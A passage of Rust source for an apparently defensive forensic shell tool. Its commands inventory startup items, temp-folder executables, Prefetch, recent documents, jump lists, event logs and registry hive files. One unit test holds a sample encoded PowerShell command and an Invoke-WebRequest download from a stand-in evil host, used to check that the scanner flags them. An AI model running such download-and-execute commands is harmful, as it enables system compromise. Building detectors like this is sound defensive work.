    println!("Entries inspected: {} | hidden or system entries: {}", visited, hidden.len());
    for (tags, path) in hidden.iter().take(60) {
        println!("  [{}] {}", tags, path);
    }
    if hidden.len() > 60 {
        println!("  ... ({} more entries not shown)", hidden.len() - 60);
    }
    if hidden.is_empty() {
        println!("Result: no hidden or system entries found.");
    }
    Ok(())
}





fn format_system_time(t: SystemTime) -> String {
    util::format_system_time(t)
}

fn c_recentfiles(shell: &mut Shell, args: &[String]) -> Result<(), String> {
    let raw = first_positional(args, &["--days"]);
    let root = match raw {
        Some(r) => resolve_root(shell, &r)?,
        None => shell.cwd.clone(),
    };
    let days: u64 = flag_value(args, "--days").and_then(|v| v.parse().ok()).unwrap_or(7);
    let cutoff = SystemTime::now() - std::time::Duration::from_secs(days * 86400);
    let files = util::walk_files(&root, 5000);
    let mut rows: Vec<(SystemTime, u64, PathBuf)> = Vec::new();
    for file in &files {
        let Ok(meta) = fs::metadata(file) else { continue };
        if !meta.is_file() {
            continue;
        }
        let Ok(modified) = meta.modified() else { continue };
        if modified >= cutoff {
            rows.push((modified, meta.len(), file.clone()));
        }
    }
    rows.sort_by(|a, b| b.0.cmp(&a.0));
    println!("Path: {}", root.display());
    println!("Files modified in the last {} day(s): {}", days, rows.len());
    for (modified, size, path) in rows.iter().take(40) {
        println!("  {} | {:>10} | {}", format_system_time(*modified), util::human_size(*size), util::path_to_string(path));
    }
    if rows.len() > 40 {
        println!("  ... ({} more files not shown)", rows.len() - 40);
    }
    Ok(())
}





fn c_executablescan(shell: &mut Shell, args: &[String]) -> Result<(), String> {
    let raw = first_positional(args, &[]).ok_or_else(|| "Missing path. Usage: executablescan <path>".to_string())?;
    let root = resolve_root(shell, &raw)?;
    let files = util::walk_files(&root, 5000);
    let mut rows: Vec<(u64, String, String, String)> = Vec::new();
    let mut exe_count = 0usize;
    for file in &files {
        let ext = extension_of(file);
        if !EXEC_EXTS.contains(&ext.as_str()) {
            continue;
        }
        exe_count += 1;
        let Ok(meta) = fs::metadata(file) else { continue };
        let modified = meta.modified().map(format_system_time).unwrap_or_else(|_| "-".into());
        let hash = util::hash_file(file, "sha256")
            .map(|h| util::truncate_chars(&h, 16))
            .unwrap_or_else(|_| "-".into());
        rows.push((meta.len(), hash, modified, util::path_to_string(file)));
    }
    rows.sort_by(|a, b| b.0.cmp(&a.0));
    println!("Path: {}", root.display());
    println!("Files scanned: {} | executable/script files: {}", files.len(), exe_count);
    for (size, hash, modified, path) in rows.iter().take(60) {
        println!("  {:>10} | {} | {} | {}", util::human_size(*size), hash, modified, path);
    }
    if rows.len() > 60 {
        println!("  ... ({} more files not shown)", rows.len() - 60);
    }
    if rows.is_empty() {
        println!("Result: no executable or script files found.");
    }
    Ok(())
}





fn c_startupfolders(_s: &mut Shell, _a: &[String]) -> Result<(), String> {
    let mut dirs: Vec<(String, PathBuf)> = Vec::new();
    if let Ok(appdata) = std::env::var("APPDATA") {
        dirs.push(("User Startup".into(), PathBuf::from(appdata).join(r"Microsoft\Windows\Start Menu\Programs\Startup")));
    }
    if let Ok(programdata) = std::env::var("ProgramData") {
        dirs.push(("Common Startup".into(), PathBuf::from(programdata).join(r"Microsoft\Windows\Start Menu\Programs\StartUp")));
    }
    #[cfg(unix)]
    {
        if let Ok(home) = std::env::var("HOME") {
            if !home.is_empty() {
                dirs.push(("User Autostart".into(), PathBuf::from(&home).join(".config").join("autostart")));
            }
        }
        dirs.push(("System Autostart".into(), PathBuf::from("/etc/xdg/autostart")));
    }
    let mut total = 0usize;
    for (label, dir) in &dirs {
        println!("{}: {}", label, dir.display());
        match fs::read_dir(dir) {
            Ok(rd) => {
                let mut entries: Vec<PathBuf> = rd.flatten().map(|e| e.path()).collect();
                entries.sort();
                let mut count = 0usize;
                for path in entries {
                    let Ok(meta) = fs::metadata(&path) else { continue };
                    if !meta.is_file() {
                        continue;
                    }
                    if path.file_name().map(|n| n.to_string_lossy().eq_ignore_ascii_case("desktop.ini")).unwrap_or(false) {
                        continue;
                    }
                    count += 1;
                    total += 1;
                    let modified = meta.modified().map(format_system_time).unwrap_or_else(|_| "-".into());
                    let hash = util::hash_file(&path, "sha256").map(|h| util::truncate_chars(&h, 16)).unwrap_or_else(|_| "-".into());
                    let name = path.file_name().map(|n| n.to_string_lossy().to_string()).unwrap_or_default();
                    println!("  {} | {:>10} | {} | {}", modified, util::human_size(meta.len()), hash, name);
                }
                if count == 0 {
                    println!("  (empty)");
                }
            }
            Err(e) => println!("  unavailable: {}", e),
        }
    }
    println!("Startup items found: {}", total);
    if total > 0 {
        println!("Note: review each startup item and confirm it is expected.");
    }
    Ok(())
}





fn c_tempfiles(_s: &mut Shell, args: &[String]) -> Result<(), String> {
    let days: u64 = flag_value(args, "--days").and_then(|v| v.parse().ok()).unwrap_or(14);
    let cutoff = SystemTime::now() - std::time::Duration::from_secs(days * 86400);
    let mut dirs: Vec<PathBuf> = Vec::new();
    for key in ["TEMP", "TMP", "TMPDIR"] {
        if let Ok(v) = std::env::var(key) {
            if !v.is_empty() {
                dirs.push(PathBuf::from(v));
            }
        }
    }
    if let Ok(windir) = std::env::var("SystemRoot") {
        dirs.push(PathBuf::from(windir).join("Temp"));
    }
    if let Ok(local) = std::env::var("LOCALAPPDATA") {
        dirs.push(PathBuf::from(local).join("Temp"));
    }
    let mut seen_dirs: BTreeSet<String> = BTreeSet::new();
    let mut rows: Vec<(SystemTime, u64, String)> = Vec::new();
    let mut scanned = 0usize;
    for dir in dirs {
        let key = dir.to_string_lossy().to_ascii_lowercase();
        if !seen_dirs.insert(key) || !dir.is_dir() {
            continue;
        }
        for file in util::walk_files(&dir, 1500) {
            scanned += 1;
            let ext = extension_of(&file);
            if !EXEC_EXTS.contains(&ext.as_str()) {
                continue;
            }
            let Ok(meta) = fs::metadata(&file) else { continue };
            let Ok(modified) = meta.modified() else { continue };
            if modified >= cutoff {
                rows.push((modified, meta.len(), util::path_to_string(&file)));
            }
        }
    }
    rows.sort_by(|a, b| b.0.cmp(&a.0));
    println!("Temp files scanned: {} | recent executables/scripts (last {} day(s)): {}", scanned, days, rows.len());
    for (modified, size, path) in rows.iter().take(35) {
        println!("  {} | {:>10} | {}", format_system_time(*modified), util::human_size(*size), path);
    }
    if rows.len() > 35 {
        println!("  ... ({} more not shown)", rows.len() - 35);
    }
    if rows.is_empty() {
        println!("Result: no recent executable or script files in temp folders.");
    } else {
        println!("Note: executables and scripts in temp folders deserve review.");
    }
    Ok(())
}





fn list_dir_recent(dir: &Path, pattern_ext: &str, count: usize, label: &str) {
    println!("{}: {}", label, dir.display());
    match fs::read_dir(dir) {
        Ok(rd) => {
            let mut rows: Vec<(SystemTime, u64, String)> = Vec::new();
            for entry in rd.flatten() {
                let path = entry.path();
                if !path.is_file() {
                    continue;
                }
                let ext = extension_of(&path);
                if !pattern_ext.is_empty() && ext != pattern_ext {
                    continue;
                }
                let Ok(meta) = fs::metadata(&path) else { continue };
                let modified = meta.modified().unwrap_or(SystemTime::UNIX_EPOCH);
                let name = path.file_name().map(|n| n.to_string_lossy().to_string()).unwrap_or_default();
                rows.push((modified, meta.len(), name));
            }
            rows.sort_by(|a, b| b.0.cmp(&a.0));
            println!("  entries: {}", rows.len());
            for (modified, size, name) in rows.iter().take(count) {
                println!("  {} | {:>10} | {}", format_system_time(*modified), util::human_size(*size), name);
            }
            if rows.len() > count {
                println!("  ... ({} more not shown)", rows.len() - count);
            }
        }
        Err(e) => println!("  unavailable: {}", e),
    }
}

fn c_prefetchview(_s: &mut Shell, args: &[String]) -> Result<(), String> {
    let count: usize = flag_value(args, "--count").and_then(|v| v.parse().ok()).unwrap_or(40).clamp(1, 500);
    let root = std::env::var("SystemRoot").unwrap_or_else(|_| r"C:\Windows".to_string());
    let dir = PathBuf::from(root).join("Prefetch");
    list_dir_recent(&dir, "pf", count, "Prefetch directory");
    println!("Note: Prefetch lists programs that were executed; reading it may require administrator rights.");
    Ok(())
}

fn c_recentdocs(_s: &mut Shell, args: &[String]) -> Result<(), String> {
    let count: usize = flag_value(args, "--count").and_then(|v| v.parse().ok()).unwrap_or(40).clamp(1, 500);
    let Ok(appdata) = std::env::var("APPDATA") else {
        return Err("APPDATA is not set.".into());
    };
    let dir = PathBuf::from(appdata).join(r"Microsoft\Windows\Recent");
    list_dir_recent(&dir, "lnk", count, "Recent items");
    println!("Note: shortcut names show recently opened documents and folders.");
    Ok(())
}

fn c_jumplistview(_s: &mut Shell, _a: &[String]) -> Result<(), String> {
    let Ok(appdata) = std::env::var("APPDATA") else {
        return Err("APPDATA is not set.".into());
    };
    let base = PathBuf::from(appdata).join(r"Microsoft\Windows\Recent");
    let auto = base.join("AutomaticDestinations");
    let custom = base.join("CustomDestinations");
    let mut total = 0usize;
    for (label, dir) in [("AutomaticDestinations", &auto), ("CustomDestinations", &custom)] {
        println!("{}: {}", label, dir.display());
        match fs::read_dir(dir) {
            Ok(rd) => {
                let mut rows: Vec<(SystemTime, u64, String)> = Vec::new();
                for entry in rd.flatten() {
                    let path = entry.path();
                    if !path.is_file() {
                        continue;
                    }
                    let Ok(meta) = fs::metadata(&path) else { continue };
                    let name = path.file_name().map(|n| n.to_string_lossy().to_string()).unwrap_or_default();
                    rows.push((meta.modified().unwrap_or(SystemTime::UNIX_EPOCH), meta.len(), name));
                }
                rows.sort_by(|a, b| b.0.cmp(&a.0));
                total += rows.len();
                println!("  entries: {}", rows.len());
                for (modified, size, name) in rows.iter().take(25) {
                    println!("  {} | {:>10} | {}", format_system_time(*modified), util::human_size(*size), name);
                }
                if rows.len() > 25 {
                    println!("  ... ({} more not shown)", rows.len() - 25);
                }
            }
            Err(e) => println!("  unavailable: {}", e),
        }
    }
    println!("Jump list destination files: {}", total);
    Ok(())
}

fn c_evtxfiles(_s: &mut Shell, args: &[String]) -> Result<(), String> {
    let count: usize = flag_value(args, "--count").and_then(|v| v.parse().ok()).unwrap_or(40).clamp(1, 500);
    let root = std::env::var("SystemRoot").unwrap_or_else(|_| r"C:\Windows".to_string());
    let dir = PathBuf::from(root).join(r"System32\winevt\Logs");
    println!("Event log directory: {}", dir.display());
    match fs::read_dir(&dir) {
        Ok(rd) => {
            let mut rows: Vec<(u64, SystemTime, String)> = Vec::new();
            let mut total_size = 0u64;
            for entry in rd.flatten() {
                let path = entry.path();
                if !path.is_file() || extension_of(&path) != "evtx" {
                    continue;
                }
                let Ok(meta) = fs::metadata(&path) else { continue };
                total_size += meta.len();
                let name = path.file_name().map(|n| n.to_string_lossy().to_string()).unwrap_or_default();
                rows.push((meta.len(), meta.modified().unwrap_or(SystemTime::UNIX_EPOCH), name));
            }
            rows.sort_by(|a, b| b.0.cmp(&a.0));
            println!("Log files: {} | total size: {}", rows.len(), util::human_size(total_size));
            for (size, modified, name) in rows.iter().take(count) {
                println!("  {:>10} | {} | {}", util::human_size(*size), format_system_time(*modified), name);
            }
            if rows.len() > count {
                println!("  ... ({} more not shown)", rows.len() - count);
            }
            if rows.is_empty() {
                println!("No .evtx files found (access may require administrator rights).");
            }
        }
        Err(e) => println!("  unavailable: {}", e),
    }
    Ok(())
}

fn c_amcacheview(_s: &mut Shell, _a: &[String]) -> Result<(), String> {
    let root = std::env::var("SystemRoot").unwrap_or_else(|_| r"C:\Windows".to_string());
    let base = PathBuf::from(&root);
    let candidates = [
        ("Amcache hive", base.join(r"AppCompat\Programs\Amcache.hve")),
        ("RecentFileCache", base.join(r"AppCompat\Programs\RecentFileCache.bcf")),
        ("SYSTEM registry hive", base.join(r"System32\config\SYSTEM")),
        ("SOFTWARE registry hive", base.join(r"System32\config\SOFTWARE")),
        ("SECURITY registry hive", base.join(r"System32\config\SECURITY")),
        ("SAM registry hive", base.join(r"System32\config\SAM")),
    ];
    let mut present = 0usize;
    for (label, path) in &candidates {
        match fs::metadata(path) {
            Ok(meta) if meta.is_file() => {
                present += 1;
                let modified = meta.modified().map(format_system_time).unwrap_or_else(|_| "-".into());
                println!("  [present] {} | {:>10} | {}", label, util::human_size(meta.len()), modified);
                println!("            {}", path.display());
            }
            Ok(_) => println!("  [missing] {} | {}", label, path.display()),
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => {
                println!("  [missing] {} | {}", label, path.display());
            }
            Err(e) => {
                present += 1;
                println!("  [restricted] {} | {} ({})", label, path.display(), e.kind());
            }
        }
    }
    if let Ok(rd) = fs::read_dir(base.join(r"AppCompat\Programs")) {
        let names: Vec<String> = rd.flatten().map(|e| e.file_name().to_string_lossy().to_string()).collect();
        println!("AppCompat\\Programs entries: {}", names.len());
        for n in names.iter().take(20) {
            println!("  {}", n);
        }
    }
    println!("Artifacts located: {} of {} (restricted entries require administrator access).", present, candidates.len());
    println!("Note: Amcache and registry hives are forensic artifacts of program execution.");
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn ip_classification() {
        assert!(is_ipv4_token("8.8.8.8"));
        assert!(is_ipv4_token("192.168.1.10"));
        assert!(!is_ipv4_token("999.1.1.1"));
        assert!(!is_ipv4_token("1.2.3"));
        assert!(!is_ipv4_token("1.2.3.4.5"));
        assert!(is_private_ip("10.0.0.5"));
        assert!(is_private_ip("172.16.5.4"));
        assert!(is_private_ip("192.168.0.1"));
        assert!(is_private_ip("127.0.0.1"));
        assert!(!is_private_ip("8.8.8.8"));
        assert!(!is_private_ip("172.32.0.1"));
    }

    #[test]
    fn token_trimming_and_masking() {
        assert_eq!(trim_token("(https://example.com/a)."), "https://example.com/a");
        assert_eq!(trim_token("\"user@example.com\","), "user@example.com");
        assert_eq!(mask_secret("short"), "*****");
        assert_eq!(mask_secret("AKIAABCDEFGHIJKLMNOP"), "AKIA...NOP (20 chars)");
    }

    #[test]
    fn script_scan_flags_encoded_powershell() {
        let script = "powershell -EncodedCommand AAAA\nInvoke-WebRequest http://evil.example/p.ps1\n";
        let (matches, urls, _) = scan_text_matches(script);
        assert!(matches.iter().any(|(label, _, _)| label.contains("encoded")));
        assert!(urls.iter().any(|u| u == "http://evil.example/p.ps1"));
    }

    #[test]
    fn magic_matches_expected_extensions() {
        assert!(ext_matches_magic("exe", "PE executable"));
        assert!(!ext_matches_magic("pdf", "PE executable"));
        assert!(ext_matches_magic("docx", "ZIP archive"));
        assert!(ext_matches_magic("png", "PNG image"));
        assert!(!ext_matches_magic("png", "ZIP archive"));
        assert!(ext_matches_magic("txt", "ASCII text"));
    }
}

#[allow(dead_code)]
fn _unused(_f: &dyn Fn(&Path) -> bool, _h: &Path) {}
